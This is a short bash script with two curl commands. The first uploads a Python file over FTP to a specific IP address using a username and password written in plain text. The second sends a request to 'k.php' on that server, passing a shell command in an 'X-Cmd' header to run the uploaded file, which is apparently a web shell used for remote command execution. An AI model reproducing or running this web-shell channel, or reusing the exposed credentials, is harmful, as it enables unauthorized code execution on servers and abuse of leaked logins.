#!/bin/bash
set +e
curl -sk -m 30 -T pgtest2.py -u 'siva@test.maninorg.com:Manin123*' "ftp://167.235.12.115/pgtest2.py" -w 'put=%{http_code}\n'
curl -sk -m 150 -H 'Host: test.maninorg.com' -H "X-Cmd: python3 /home/maninorg/test.maninorg.com/pgtest2.py 2>&1; echo PGDONE" "https://167.235.12.115/k.php"
